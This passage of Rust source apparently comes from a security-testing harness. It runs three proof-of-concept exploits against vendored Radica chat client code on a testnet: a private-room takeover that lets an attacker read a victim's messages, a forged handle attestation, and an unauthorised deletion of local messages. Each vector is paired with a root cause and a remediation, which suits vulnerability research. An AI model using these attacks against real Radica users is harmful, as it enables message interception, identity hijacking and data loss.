//! Radica client-fold vectors (FDA-R-07, FDA-R-08, FDA-R-09) executed against the real
//! vulnerable client modules vendored under `assets/radica-client/` (Radica @ `1f02a0d1`, MIT).
//!
//! * FDA-R-07 `radica.room-takeover` — attacker `private_room` descriptor in a real `room/<id>`
//!   log (on-node PUT/UPDATE) + real `foldRoom` / `PrivateRoomManager` / crypto: attacker becomes
//!   creator, the victim adopts the attacker-sealed room key and the attacker reads the victim's
//!   next message. Room id is leaked through the victim's public `inbox/<pk>` log.
//! * FDA-R-08 `radica.handles-fold-trust` — real `foldHandles` accepts a forged `handle_attest`
//!   from a trusted issuer author with an invalid signature / no PoW; the victim wins the fold
//!   without the forged attestation. Defense-in-depth (shipped callers verify).
//! * FDA-R-09 `radica.chat-delete-local` — the exact `chat_delete` / `chat_burn` branch from the
//!   vendored `ui/src/freenet.ts` (handler-level extraction, TypeScript annotation stripped) is
//!   executed against a localStorage stub: an attacker-authored entry removes the victim's local
//!   message because the handler never checks the entry author.
//!
//! The client modules run in Node (`node --experimental-strip-types`, Node >= 22). If Node or the
//! vendored fixtures are unavailable the vector fails with a clear diagnostic. The rest of the
//! attack engine (Calliope/Radica WASM vectors) does not require Node.

use crate::attacks::radica::{base_details, fresh_log, get_state_at, pick_node};
use crate::attacks::*;
use crate::freenet::contracts::unique_suffix;
use crate::freenet::radica as rc;
use crate::freenet::ws::{blake3_hex, BIG_TIMEOUT};
use crate::keys;
use crate::model::*;
use crate::state::AppState;
use anyhow::{anyhow, Context, Result};
use ed25519_dalek::{Signature, Verifier, VerifyingKey};
use serde_json::{json, Value};
use std::path::PathBuf;
use std::sync::Arc;

pub const RADICA_CLIENT_COMMIT: &str = "1f02a0d1";
const FIXED_TS: u64 = 1_700_000_000_000;

fn client_dir(state: &AppState) -> PathBuf {
    if let Ok(p) = std::env::var("LOOPHOLE_RADICA_CLIENT") {
        let p = p.trim();
        if !p.is_empty() {
            return PathBuf::from(p);
        }
    }
    state.config.assets_dir.join("radica-client")
}

fn node_available() -> bool {
    std::process::Command::new("node")
        .arg("--version")
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false)
}

/// Run one vendored Radica client oracle. `input` is passed as JSON via
/// `LOOPHOLE_ORACLE_INPUT`; the oracle prints exactly one JSON object on stdout.
fn run_node_oracle(state: &AppState, script: &str, input: &Value) -> Result<Value> {
    let dir = client_dir(state);
    let script_path = dir.join("oracle").join(script);
    if !script_path.is_file() {
        return Err(anyhow!(
            "vendored Radica client fixture not found: {} (run from the repository or set LOOPHOLE_RADICA_CLIENT / LOOPHOLE_ASSETS_DIR)",
            script_path.display()
        ));
    }
    if !node_available() {
        return Err(anyhow!(
            "Node.js is required for Radica client-fold vectors (FDA-R-07/R-08/R-09): install Node 22+ with --experimental-strip-types"
        ));
    }
    let output = std::process::Command::new("node")
        .arg("--experimental-strip-types")
        .arg(&script_path)
        .env("LOOPHOLE_ORACLE_INPUT", input.to_string())
        .env("LOOPHOLE_RADICA_CLIENT", &dir)
        .current_dir(&dir)
        .output()
        .with_context(|| format!("spawn node for {}", script_path.display()))?;
    let stdout = String::from_utf8_lossy(&output.stdout).to_string();
    let stderr = String::from_utf8_lossy(&output.stderr).to_string();
    if !output.status.success() {
        return Err(anyhow!(
            "Radica client oracle '{}' failed (exit {:?}): {}",
            script,
            output.status.code(),
            stderr.chars().take(1600).collect::<String>()
        ));
    }
    let start = stdout
        .find('{')
        .ok_or_else(|| anyhow!("oracle '{}' printed no JSON (stdout: {})", script, stdout.chars().take(400).collect::<String>()))?;
    let end = stdout
        .rfind('}')
        .ok_or_else(|| anyhow!("oracle '{}' printed malformed JSON", script))?;
    serde_json::from_str::<Value>(&stdout[start..=end]).with_context(|| format!("parse oracle '{}' output", script))
}

fn entry_from_json(v: &Value) -> Result<rc::LogEntry> {
    serde_json::from_value::<rc::LogEntry>(v.clone()).with_context(|| format!("decode oracle log entry: {v}"))
}

fn entry_matches(stored: &rc::LogEntry, expected: &rc::LogEntry) -> bool {
    stored.author == expected.author
        && stored.id == expected.id
        && stored.ts == expected.ts
        && stored.body == expected.body
        && stored.sig == expected.sig
        && stored.nonce == expected.nonce
        && stored.v == expected.v
}

/// Ed25519 verification of a Radica log v2 entry (the check shipped callers perform).
fn verify_entry_signature(entry: &rc::LogEntry, params_hex: &str) -> bool {
    let Ok(pk_bytes) = hex::decode(&entry.author) else { return false };
    let Ok(pk_arr) = <[u8; 32]>::try_from(pk_bytes.as_slice()) else { return false };
    let Ok(vk) = VerifyingKey::from_bytes(&pk_arr) else { return false };
    let Ok(sig_bytes) = hex::decode(&entry.sig) else { return false };
    let Ok(sig_arr) = <[u8; 64]>::try_from(sig_bytes.as_slice()) else { return false };
    let sig = Signature::from_bytes(&sig_arr);
    let msg = rc::entry_msg2(params_hex, entry);
    vk.verify(msg.as_bytes(), &sig).is_ok()
}

// ===========================================================================
// FDA-R-07  radica.room-takeover
// ===========================================================================

pub async fn attack_room_takeover(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = unique_suffix("r07");
    let oracle_in = json!({"now": now_ms(), "unique": unique});
    let out = run_node_oracle(state, "room_takeover.mjs", &oracle_in)
        .context("FDA-R-07 client oracle (vendored Radica client modules)")?;

    let room_id = out["roomId"].as_str().unwrap_or_default().to_string();
    let room_log = out["roomLog"].as_str().unwrap_or_default().to_string();
    let inbox_log = out["inboxLog"].as_str().unwrap_or_default().to_string();
    let creator_pk = out["keys"]["creator"].as_str().unwrap_or_default().to_string();
    let victim_pk = out["keys"]["victim"].as_str().unwrap_or_default().to_string();
    let attacker_pk = out["keys"]["attacker"].as_str().unwrap_or_default().to_string();
    let entry_creator = entry_from_json(&out["entries"]["creator"])?;
    let entry_attacker = entry_from_json(&out["entries"]["attacker"])?;
    let entry_invite = entry_from_json(&out["entries"]["invite"])?;
    let room_params = hex::decode(out["params"]["room_hex"].as_str().unwrap_or_default())
        .context("decode room params hex from oracle")?;
    let inbox_params = hex::decode(out["params"]["inbox_hex"].as_str().unwrap_or_default())
        .context("decode inbox params hex from oracle")?;
    let verdict = &out["verdict"];
    let oracle_all_pass = verdict["all_pass"].as_bool().unwrap_or(false);

    let mut evidence: Vec<EvidenceDraft> = Vec::new();
    let mut observations: Vec<String> = Vec::new();
    let mut steps: Vec<String> = Vec::new();
    let mut facts: Vec<String> = Vec::new();

    // 1) Room log: fresh PUT of the honest creator descriptor, then attacker descriptor update.
    let initial_state = rc::log_state_from(vec![entry_creator.clone()]).to_bytes()?;
    let room_inst = fresh_log(
        state,
        &env.testnet_id,
        &format!("r07-room-{unique}"),
        &room_params,
        Some(initial_state.clone()),
    )
    .await?;
    let node = pick_node(ctx, &room_inst);
    let ws_url = room_inst.ws(node)?.to_string();
    let creator_state_bytes = get_state_at(&room_inst, node).await?;
    let creator_state = rc::LogState::from_bytes(&creator_state_bytes)?;
    let creator_key = rc::LogState::entry_key(&entry_creator);
    let creator_present = creator_state.entries.get(&creator_key).map(|e| entry_matches(e, &entry_creator)).unwrap_or(false);
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "Room log state after honest creator descriptor PUT",
        creator_state_bytes.clone(),
        json!({"hash": blake3_hex(&creator_state_bytes), "entries": rc::describe_log(&creator_state)}),
    ));
    observations.push(format!(
        "honest creator descriptor stored by first PUT on node {node}: update_ok/present={creator_present}, entries={}, log key={}",
        creator_state.entries.len(),
        room_inst.freenet_id
    ));

    let delta = rc::log_state_from(vec![entry_attacker.clone()]).to_bytes()?;
    let update_req = request_payload(
        "UpdateData::Delta",
        node,
        &ws_url,
        &room_inst.freenet_id,
        &room_inst.params_hex,
        Some(&delta),
        json!({
            "entry": {"author": entry_attacker.author, "id": entry_attacker.id, "ts": entry_attacker.ts, "v": 2},
            "reason": "attacker private_room descriptor with creator=attacker and attacker-sealed keys",
            "room_id": room_id,
            "attacker_ts_within_skew": out["setup"]["attacker_ts_within_skew"],
        }),
    );
    let r = send_update(&room_inst, node, "delta", &delta, BIG_TIMEOUT).await?;
    let attacker_state_bytes = get_state_at(&room_inst, node).await?;
    let attacker_state = rc::LogState::from_bytes(&attacker_state_bytes)?;
    let attacker_key = rc::LogState::entry_key(&entry_attacker);
    let stored_creator = attacker_state.entries.get(&creator_key);
    let stored_attacker = attacker_state.entries.get(&attacker_key);
    let creator_stored = stored_creator.map(|e| entry_matches(e, &entry_creator)).unwrap_or(false);
    let attacker_stored = stored_attacker.map(|e| entry_matches(e, &entry_attacker)).unwrap_or(false);
    let entries_match = creator_stored && attacker_stored;
    let update_ok = r.is_update_ok();
    steps.push(format!(
        "Published the honest creator descriptor (creator={creator_pk}) to a fresh room log ({room_log}) via first PUT, then appended the attacker descriptor (creator={attacker_pk}, keys_enc_pub={attacker_pk}) via UpdateData::Delta: update_ok={update_ok}, stored entries={} (creator present={creator_stored}, attacker present={attacker_stored}).",
        attacker_state.entries.len()
    ));
    observations.push(format!(
        "attacker private_room descriptor accepted by log-contract update: update_ok={update_ok}, stored creator={creator_stored}, stored attacker={attacker_stored}, entries={}",
        attacker_state.entries.len()
    ));
    evidence.push(json_draft(
        EvidenceKind::Request,
        "Room takeover entries and node update request",
        &json!({
            "params": out["params"],
            "entries": out["entries"],
            "setup": out["setup"],
            "update_request": update_req,
            "oracle_input": oracle_in,
        }),
    ));
    evidence.push(bytes_draft(
        EvidenceKind::StateAfter,
        "Room log state after attacker private_room descriptor",
        attacker_state_bytes.clone(),
        json!({"hash": blake3_hex(&attacker_state_bytes), "entries": rc::describe_log(&attacker_state)}),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "Room update response and stored-entry comparison",
        &json!({
            "update": response_payload(&r),
            "creator_stored": creator_stored,
            "attacker_stored": attacker_stored,
            "entries_match_oracle_entries": entries_match,
            "entries_after": attacker_state.entries.len(),
        }),
    ));

    // 2) Room id discoverability: the room_invite is in the victim's public inbox/<pk> log.
    let invite_initial = rc::log_state_from(vec![entry_invite.clone()]).to_bytes()?;
    let inbox_inst = fresh_log(
        state,
        &env.testnet_id,
        &format!("r07-inbox-{unique}"),
        &inbox_params,
        Some(invite_initial),
    )
    .await?;
    let inbox_node = pick_node(ctx, &inbox_inst);
    let inbox_bytes = get_state_at(&inbox_inst, inbox_node).await?;
    let inbox_state = rc::LogState::from_bytes(&inbox_bytes)?;
    let invite_key = rc::LogState::entry_key(&entry_invite);
    let invite_stored = inbox_state.entries.get(&invite_key).map(|e| entry_matches(e, &entry_invite)).unwrap_or(false);
    let room_id_in_inbox = invite_stored && String::from_utf8_lossy(&inbox_bytes).contains(&room_id);
    observations.push(format!(
        "room id discoverable: room_invite stored in public {inbox_log} (invite={invite_stored}, contains room_id={room_id_in_inbox}, inbox key={})",
        inbox_inst.freenet_id
    ));
    steps.push(format!(
        "Published the creator's room_invite into the victim's public inbox log {inbox_log}: stored={invite_stored}, room id readable in the inbox state={room_id_in_inbox}."
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "Public inbox discovery of the room id",
        &json!({
            "inbox_log": inbox_log,
            "inbox_key": inbox_inst.freenet_id,
            "invite_entry": entry_invite,
            "invite_stored": invite_stored,
            "room_id_in_public_inbox": room_id_in_inbox,
            "note": "room_invite entries (with the room id) are written to inbox/<member>; inbox/<pk> is an open log-contract entry readable by anyone who knows the pubkey.",
        }),
    ));

    // 3) Real client oracle results (fold + manager + crypto); no node involved in this part.
    let fold_attacker_won = out["fold"]["after_attacker_descriptor"]["attacker_won"].as_bool().unwrap_or(false);
    let victim_adopted = out["client"]["victim_adopted_attacker_key"].as_bool().unwrap_or(false);
    let attacker_reads = out["confidentiality"]["attacker_can_read_future_messages"].as_bool().unwrap_or(false);
    evidence.push(json_draft(
        EvidenceKind::Note,
        "Radica client oracle results (real fold/manager/crypto, vendored @ 1f02a0d1)",
        &json!({
            "oracle": out["oracle"],
            "source": out["source"],
            "modules": out["modules"],
            "noble": out["noble"],
            "fold": out["fold"],
            "client": out["client"],
            "confidentiality": out["confidentiality"],
            "verdict": out["verdict"],
        }),
    ));
    steps.push(format!(
        "Ran the real vendored client modules: foldRoom selected the attacker as creator (attacker_won={fold_attacker_won}); PrivateRoomManager stored the attacker's room/keys and getPrivateRoomKey returned the attacker key (adopted={victim_adopted}); the victim's next message encrypted under that key decrypted for the attacker (readable={attacker_reads})."
    ));
    observations.push(format!(
        "real client fold/manager/crypto: attacker_is_creator={fold_attacker_won}, victim_adopted_attacker_key={victim_adopted}, attacker_reads_future_message={attacker_reads}"
    ));

    let proven = update_ok
        && creator_stored
        && attacker_stored
        && entries_match
        && invite_stored
        && room_id_in_inbox
        && oracle_all_pass
        && fold_attacker_won
        && victim_adopted
        && attacker_reads;

    if proven {
        facts.push(format!(
            "FDA-R-07: a room/{room_id} log accepted an attacker private_room descriptor (creator={attacker_pk}, keys_enc_pub={attacker_pk}) via UpdateData::Delta after the honest creator descriptor was stored; the real Radica client fold selected the attacker as creator, the victim's PrivateRoomManager adopted the attacker-sealed room key and the attacker decrypted the victim's next message."
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "On a real radica_log.wasm room/<id> log ({room_log}, instance {}), an attacker descriptor with creator={attacker_pk} and keys_enc_pub={attacker_pk} was accepted by update_state after the honest creator descriptor was stored ({update_ok}). The real vendored client modules then folded the attacker as creator (fold attacker_won={fold_attacker_won}), the victim's PrivateRoomManager stored the attacker's room and getPrivateRoomKey returned the attacker-sealed key (adopted={victim_adopted}), and the victim's next message decrypted for the attacker (readable={attacker_reads}). The room id was readable from the victim's public inbox log ({room_id_in_inbox}).",
            room_inst.freenet_id
        ),
        root_cause: "`room/<id>` is an open log-contract (anyone may append with PoW; FDA-R-06) and shared/roomFold.js `foldRoom` accepts any `private_room` descriptor whose `room.id` matches and whose `room.creator` equals the entry author, with the last descriptor by ts winning. `PrivateRoomManager.mergeFoldedRoom` stores the fold's creator/keys for native rooms and `getPrivateRoomKey` opens `encrypted_keys[me]` with `keys_enc_pub` first, so an attacker-sealed key is adopted and used for future messages. Room ids are written into public `inbox/<pk>` logs as `room_invite` entries.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Bind room descriptors to the original room creator (store/verify the creator identity or a room-id commitment outside the open log); do not let later descriptors replace creator/keys_enc_pub; verify the descriptor's signature/authorization against room membership/creator on every fold; treat room ids as capability material or encrypt invites; and prevent the victim client from adopting a changed keys_enc_pub without explicit user confirmation.".to_string(),
        target: format!(
            "radica_log.wasm room/<id> instance {} + Radica client folds (roomFold.js, privateRooms.ts, crypto.ts @ 1f02a0d1)",
            room_inst.freenet_id
        ),
        facts: facts.clone(),
        evidence,
        details: base_details(
            &room_inst,
            json!({
                "node": node,
                "room_id": room_id,
                "room_log": room_log,
                "inbox_log": inbox_log,
                "inbox_instance_id": inbox_inst.db_id,
                "inbox_freenet_instance_id": inbox_inst.freenet_id,
                "creator": creator_pk,
                "victim": victim_pk,
                "attacker": attacker_pk,
                "update_ok": update_ok,
                "creator_stored": creator_stored,
                "attacker_stored": attacker_stored,
                "entries_match_oracle_entries": entries_match,
                "entries_after": attacker_state.entries.len(),
                "room_id_in_public_inbox": room_id_in_inbox,
                "fold_attacker_is_creator": fold_attacker_won,
                "victim_adopted_attacker_key": victim_adopted,
                "attacker_reads_future_message": attacker_reads,
                "oracle_verdict": out["verdict"],
                "oracle_modules": out["modules"],
                "oracle_source": out["source"],
                "radica_client_commit": RADICA_CLIENT_COMMIT,
            }),
        ),
    };
    Ok(AttackRun { result, instance_id: Some(room_inst.db_id.clone()) })
}

// ===========================================================================
// FDA-R-08  radica.handles-fold-trust
// ===========================================================================

pub async fn attack_handles_fold_trust(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = unique_suffix("r08");
    let attester_pk = rc::PROD_HANDLE_ISSUERS[1].to_string();
    let issuers: Vec<String> = rc::PROD_HANDLE_ISSUERS.iter().map(|s| s.to_string()).collect();
    let victim_pk = keys::pubkey_hex(keys::VICTIM_LABEL);
    let attacker_pk = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let handle = "loopholefold";
    let params = rc::handles_log_params(&unique);
    let params_hex = hex::encode(&params);
    let victim_id = rc::claim_id("loopholefoldvic");
    let attacker_id = rc::claim_id("loopholefoldatk");
    // Victim claims at T; attacker claims later at T+1 so the victim wins Tier 2 on chronology.
    let victim_claim = rc::handle_claim_entry(keys::VICTIM_LABEL, &params_hex, &victim_id, handle, FIXED_TS);
    let attacker_claim = rc::handle_claim_entry(keys::ATTACKER_LABEL, &params_hex, &attacker_id, handle, FIXED_TS + 1);
    // Forged attestation from the production attester pubkey: invalid signature and no PoW.
    let forged_id = format!("handle_attest:forged-{unique}");
    let forged = rc::LogEntry {
        author: attester_pk.clone(),
        id: forged_id.clone(),
        ts: FIXED_TS + 5001,
        body: rc::handle_attest_body(&attacker_pk, handle, attacker_claim.ts, &attacker_claim.sig, FIXED_TS + 5000),
        sig: "00".repeat(64),
        cert: None,
        v: Some(2),
        nonce: 0,
    };
    let forged_key = format!("{attester_pk}:{forged_id}");

    let victim_sig_ok = verify_entry_signature(&victim_claim, &params_hex);
    let attacker_sig_ok = verify_entry_signature(&attacker_claim, &params_hex);
    let forged_sig_ok = verify_entry_signature(&forged, &params_hex);
    let forged_pow_bits = rc::pow_bits(&rc::entry_msg2(&params_hex, &forged));
    let forged_pow_ok = forged_pow_bits >= rc::POW_BITS;

    let oracle_in = json!({
        "entries": [victim_claim, attacker_claim, forged],
        "forged_entry_key": forged_key,
        "issuers": issuers,
        "handle": handle,
        "attacker": attacker_pk,
        "victim": victim_pk,
        "params_hex": params_hex,
    });
    let out = run_node_oracle(state, "handles_fold_trust.mjs", &oracle_in)
        .context("FDA-R-08 client fold oracle (vendored shared/handles.js)")?;
    let verdict = &out["verdict"];
    let oracle_all_pass = verdict["all_pass"].as_bool().unwrap_or(false);
    let attacker_owns_with = verdict["attacker_owns_handle_with_forged_attestation"].as_bool().unwrap_or(false);
    let victim_owns_without = verdict["victim_owns_handle_without_forged_attestation"].as_bool().unwrap_or(false);

    let proven = oracle_all_pass
        && attacker_owns_with
        && victim_owns_without
        && !forged_sig_ok
        && !forged_pow_ok
        && victim_sig_ok
        && attacker_sig_ok
        && !verdict["forged_signature_valid"].as_bool().unwrap_or(true)
        && !verdict["forged_pow_ok"].as_bool().unwrap_or(true);

    let mut evidence: Vec<EvidenceDraft> = Vec::new();
    evidence.push(json_draft(
        EvidenceKind::Note,
        "Vendor provenance — Radica handles fold",
        &json!({
            "oracle": out["oracle"],
            "source": out["source"],
            "modules": out["modules"],
            "radica_client_commit": RADICA_CLIENT_COMMIT,
            "verification": "Rust ed25519-dalek verification of the forged attestation, plus the Node oracle's independent signature + 12-bit PoW checks",
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Request,
        "Handles log entries: victim claim, attacker claim, forged attestation",
        &json!({
            "params_hex": params_hex,
            "params_utf8": String::from_utf8_lossy(&params),
            "handle": handle,
            "issuers": rc::PROD_HANDLE_ISSUERS,
            "victim_claim": victim_claim,
            "attacker_claim": attacker_claim,
            "forged_attestation": forged,
            "forged_entry_key": forged_key,
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "foldHandles results with and without the forged attestation",
        &json!({
            "fold_with_forged_attestation": out["fold_with_forged_attestation"],
            "fold_without_forged_attestation": out["fold_without_forged_attestation"],
            "entry_checks": out["entry_checks"],
            "rust_checks": {
                "victim_claim_signature_valid": victim_sig_ok,
                "attacker_claim_signature_valid": attacker_sig_ok,
                "forged_attestation_signature_valid": forged_sig_ok,
                "forged_attestation_pow_bits": forged_pow_bits,
                "forged_attestation_pow_ok": forged_pow_ok,
            },
            "verdict": verdict,
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Note,
        "Scope / defense-in-depth context",
        &json!({
            "note": "foldHandles trusts a handle_attest entry's author field and claim_sig without verifying the entry signature or PoW. Shipped callers (ui/src/logStore.ts, attester/src/core.js verifyLogEntry) verify entries before folding and the log-contract rejects the forged entry signature, so this is a defense-in-depth / trust-boundary issue (no remote bypass found).",
            "source_refs": ["shared/handles.js analyzeEntries/foldFromAnalyzed", "ui/src/logStore.ts", "attester/src/core.js", "log-contract/src/lib.rs check"],
        }),
    ));

    let steps = vec![
        format!("Built a victim handle_claim for @{handle} at ts {FIXED_TS} and an attacker handle_claim at ts {} (later, so the victim wins the Tier-2 chronology).", FIXED_TS + 1),
        format!("Crafted a handle_attest entry authored by the production attester {attester_pk} for the attacker, with an all-zero signature and nonce 0 (observed_at={}).", FIXED_TS + 5000),
        format!("Ran the real vendored foldHandles: with the forged attestation the attacker owns @{handle} (attacker_owns={attacker_owns_with}); without it the victim owns @{handle} (victim_owns={victim_owns_without})."),
        format!("Verified the forged entry: ed25519 signature valid={forged_sig_ok}, PoW bits={forged_pow_bits} (ok={forged_pow_ok}); the two claims verify (victim={victim_sig_ok}, attacker={attacker_sig_ok})."),
        "Concluded foldHandles/planHandleAttestations do not verify entry signatures or PoW; callers must verify before folding (shipped callers do).".to_string(),
    ];
    let observations = vec![
        format!("foldHandles with forged attestation: attacker owns @{handle}={attacker_owns_with}"),
        format!("foldHandles without forged attestation: victim owns @{handle}={victim_owns_without}"),
        format!("forged attestation author={attester_pk} (production attester): signature_valid={forged_sig_ok}, pow_bits={forged_pow_bits}, pow_ok={forged_pow_ok}"),
        format!("claims verified: victim={victim_sig_ok}, attacker={attacker_sig_ok}"),
    ];
    let mut facts = Vec::new();
    if proven {
        facts.push(format!(
            "FDA-R-08: real foldHandles (shared/handles.js @ 1f02a0d1) resolved @{handle} to attacker {attacker_pk} when given a handle_attest entry authored by trusted issuer {attester_pk} with an invalid signature (all zeros) and no PoW; without that entry the fold resolved @{handle} to victim {victim_pk}. The forged entry's signature and PoW both fail verification."
        ));
    }

    let mut details = json!({
        "testnet_id": env.testnet_id,
        "handle": handle,
        "params_hex": params_hex,
        "victim": victim_pk,
        "attacker": attacker_pk,
        "forged_entry_author": attester_pk,
        "forged_entry_key": forged_key,
        "issuers": rc::PROD_HANDLE_ISSUERS,
        "forged_signature_valid": forged_sig_ok,
        "forged_pow_bits": forged_pow_bits,
        "forged_pow_ok": forged_pow_ok,
        "victim_claim_signature_valid": victim_sig_ok,
        "attacker_claim_signature_valid": attacker_sig_ok,
        "fold_with_forged_attestation": out["fold_with_forged_attestation"],
        "fold_without_forged_attestation": out["fold_without_forged_attestation"],
        "oracle_verdict": verdict,
        "oracle_modules": out["modules"],
        "oracle_source": out["source"],
        "radica_client_commit": RADICA_CLIENT_COMMIT,
    });
    if let Some(o) = details.as_object_mut() {
        o.insert("client_fold_only".into(), json!("No node interaction is required: this is a client-side fold trust-boundary issue; the log-contract would reject the forged entry signature."));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "The real vendored Radica foldHandles (shared/handles.js) gave @{handle} to attacker {attacker_pk} when supplied with a handle_attest entry authored by trusted issuer {attester_pk} but signed with an all-zero signature and no PoW ({attacker_owns_with}); the same entry fails ed25519 signature verification (valid={forged_sig_ok}) and PoW ({forged_pow_bits} bits < {}). Without that attestation, the fold gives @{handle} to the victim {victim_pk} ({victim_owns_without}), showing the fold trusts the unverified attestation author/claim_sig fields. This is defense-in-depth: shipped callers verify entries before folding and the log-contract rejects the forged signature.",
            rc::POW_BITS
        ),
        root_cause: "`foldHandles`/`planHandleAttestations` in shared/handles.js parse `handle_attest` entries based on the author field and the attestation body (owner/handle/claim_sig/observed_at) without verifying the entry's Ed25519 signature or PoW. Any caller that folds log entries directly (without a verify pass such as LogStore.take or attester verifyLogEntry) would accept a forged attestation from a trusted issuer identity. Shipped callers do verify; the log-contract rejects the signature, so no remote bypass was found.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Verify entry signatures and PoW inside foldHandles/planHandleAttestations (or require pre-verified entries via a guarded type/loader); never trust the author field or attestation fields without cryptographic verification; keep signature/PoW verification mandatory on every client and integration path that reads the handles log.".to_string(),
        target: format!("shared/handles.js (Radica client fold) @ {RADICA_CLIENT_COMMIT} — vendored Radica client fixture"),
        facts: facts.clone(),
        evidence,
        details,
    };
    Ok(AttackRun { result, instance_id: None })
}

// ===========================================================================
// FDA-R-09  radica.chat-delete-local
// ===========================================================================

pub async fn attack_chat_delete_local(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = unique_suffix("r09");
    let victim_pk = keys::pubkey_hex(keys::VICTIM_LABEL);
    let attacker_pk = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let room = format!("dm_{unique}");
    let oracle_in = json!({"victim": victim_pk, "attacker": attacker_pk, "room": room});
    let out = run_node_oracle(state, "chat_delete.mjs", &oracle_in)
        .context("FDA-R-09 handler oracle (vendored ui/src/freenet.ts)")?;
    let verdict = &out["verdict"];
    let oracle_all_pass = verdict["all_pass"].as_bool().unwrap_or(false);
    let delete_removed = verdict["attacker_delete_removes_victim_message"].as_bool().unwrap_or(false);
    let burn_removed = verdict["attacker_burn_removes_message"].as_bool().unwrap_or(false);
    let control_kept = verdict["control_chat_read_keeps_messages"].as_bool().unwrap_or(false);
    let handler_references_author = verdict["handler_references_author"].as_bool().unwrap_or(true);
    let proven = oracle_all_pass && delete_removed && burn_removed && control_kept && !handler_references_author;

    let source = out["source"].clone();
    let mut evidence: Vec<EvidenceDraft> = Vec::new();
    evidence.push(json_draft(
        EvidenceKind::Note,
        "Vendor provenance and extraction — Radica inbox handler",
        &json!({
            "oracle": out["oracle"],
            "source": source,
            "radica_client_commit": RADICA_CLIENT_COMMIT,
            "limitation": source["limitation"],
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Request,
        "Extracted chat_delete/chat_burn handler and crafted entry bodies",
        &json!({
            "handler_source": out["handler_source"],
            "handler_references_author": handler_references_author,
            "scenarios": out["scenarios"],
            "room": room,
            "victim": victim_pk,
            "attacker": attacker_pk,
        }),
    ));
    evidence.push(json_draft(
        EvidenceKind::Response,
        "Handler execution results (localStorage stub)",
        &json!({
            "scenarios": out["scenarios"],
            "verdict": verdict,
            "source": {
                "file": source["file"],
                "file_sha256": source["file_sha256"],
                "handler_start_line": source["handler_start_line"],
                "handler_end_line": source["handler_end_line"],
            },
        }),
    ));

    let steps = vec![
        format!("Extracted the exact inbox chat_delete/chat_burn branch from vendored ui/src/freenet.ts lines {}-{} (sha256 {}); only the TypeScript annotation `: ChatMessage[]` was stripped.", source["handler_start_line"], source["handler_end_line"], source["file_sha256"]),
        format!("Seeded a localStorage stub with the victim's local chat messages in `freenet_chat_{room}` and executed the handler with an attacker-authored `chat_delete` body: the victim's message was removed (removed={delete_removed})."),
        format!("Repeated with an attacker-authored `chat_burn` body: the target message was removed (removed={burn_removed})."),
        format!("Control: a `chat_read` body does not enter the delete/burn branch and leaves the messages intact (kept={control_kept})."),
        format!("Audited the extracted branch: it never references the log entry author (handler_references_author={handler_references_author}), so any author's delete/burn entry can remove local messages."),
    ];
    let observations = vec![
        format!("attacker-authored chat_delete removed victim local message: {delete_removed} (messages {} -> {})", out["scenarios"]["chat_delete"]["messages_before"], out["scenarios"]["chat_delete"]["messages_after"]),
        format!("attacker-authored chat_burn removed local message: {burn_removed} (messages {} -> {})", out["scenarios"]["chat_burn"]["messages_before"], out["scenarios"]["chat_burn"]["messages_after"]),
        format!("control chat_read kept messages: {control_kept}; handler references author: {handler_references_author}"),
        format!("source: ui/src/freenet.ts:{}–{} @ {RADICA_CLIENT_COMMIT}, sha256 {}", source["handler_start_line"], source["handler_end_line"], source["file_sha256"]),
    ];
    let mut facts = Vec::new();
    if proven {
        facts.push(format!(
            "FDA-R-09: the exact inbox chat_delete/chat_burn branch from Radica ui/src/freenet.ts:{}–{} @ 1f02a0d1 removes messages from local `freenet_chat_<roomId>` storage when given an attacker-authored delete/burn body (delete removed={delete_removed}, burn removed={burn_removed}); the handler contains no entry-author check. Handler-level execution against a localStorage stub; the full browser UI persistence path was not booted.",
            source["handler_start_line"], source["handler_end_line"]
        ));
    }

    let title = if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) };
    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::Medium } else { Confidence::Low },
        severity: def.severity,
        title,
        summary: format!(
            "Executed the exact inbox chat_delete/chat_burn handler branch from vendored Radica ui/src/freenet.ts:{}–{} @ 1f02a0d1 against a localStorage stub: an attacker-authored chat_delete removed the victim's local message ({delete_removed}), an attacker-authored chat_burn removed another local message ({burn_removed}), while a control chat_read kept them ({control_kept}). The branch never reads the log entry author ({handler_references_author}), so any author's delete/burn entry is honoured. Handler-level reproduction; the full browser UI persistence path was not booted.",
            source["handler_start_line"], source["handler_end_line"]
        ),
        root_cause: "The inbox fold branch for `chat_delete`/`chat_burn` in ui/src/freenet.ts deletes messages from local `freenet_chat_<roomId>` storage whenever an entry body carries a matching roomId/messageId. It does not check that the entry author (`e.author`) is the original sender, the local user, or a room participant, nor does it require the message id to belong to the author; any writer to the inbox log can therefore delete or burn another user's local message state on clients that process the entry.".to_string(),
        exploit_steps: steps,
        observations,
